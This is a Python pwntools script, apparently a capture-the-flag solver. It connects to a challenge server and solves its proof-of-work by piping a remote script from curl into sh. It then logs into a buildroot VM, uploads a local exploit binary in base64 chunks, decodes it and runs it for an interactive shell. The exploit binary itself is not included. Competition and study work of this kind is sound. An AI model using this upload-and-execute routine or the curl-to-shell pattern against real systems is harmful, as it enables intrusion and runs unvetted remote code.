#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("solve_tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    io = remote(HOST, PORT)
    data_recv = io.recvuntil(b"solution:", timeout=60).decode()
    sol = solve_pow(data_recv)
    if not sol:
        print("[-] PoW fail")
        return

    io.sendline(sol.encode())
    print("[*] Waiting boot...")
    io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    print("[*] Uploading via printf...")
    io.sendline(b"rm -f /tmp/e.b64 /tmp/e")
    time.sleep(0.2)

    # Use printf with small chunks, no special chars in base64
    chunk_size = 400
    chunks = [b64[i:i+chunk_size] for i in range(0, len(b64), chunk_size)]

    for i, chunk in enumerate(chunks):
        # Use printf instead of echo for more control
        cmd = f"printf '%s' '{chunk}'>>/tmp/e.b64"
        io.sendline(cmd.encode())
        time.sleep(0.02)
        if i % 100 == 0:
            print(f"[*] {i}/{len(chunks)} ({i*100//len(chunks)}%)")
            # Drain any output periodically
            try: io.recv(timeout=0.1)
            except: pass

    time.sleep(3)

    print("[*] Checking size...")
    io.sendline(b"wc -c /tmp/e.b64; echo DONE")
    time.sleep(1)
    try:
        out = io.recvuntil(b"DONE", timeout=5)
        print(out.decode(errors='ignore'))
    except Exception as e:
        print(f"Error: {e}")

    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e && echo DECODED")
    time.sleep(2)
    try:
        out = io.recvuntil(b"DECODED", timeout=5)
        print(out.decode(errors='ignore'))
    except Exception as e:
        print(f"Error: {e}")

    io.sendline(b"ls -la /tmp/e; file /tmp/e; echo READY")
    time.sleep(1)
    try:
        out = io.recvuntil(b"READY", timeout=5)
        print(out.decode(errors='ignore'))
    except Exception as e:
        print(f"Error: {e}")

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

    io.interactive()

if __name__ == "__main__":
    main()
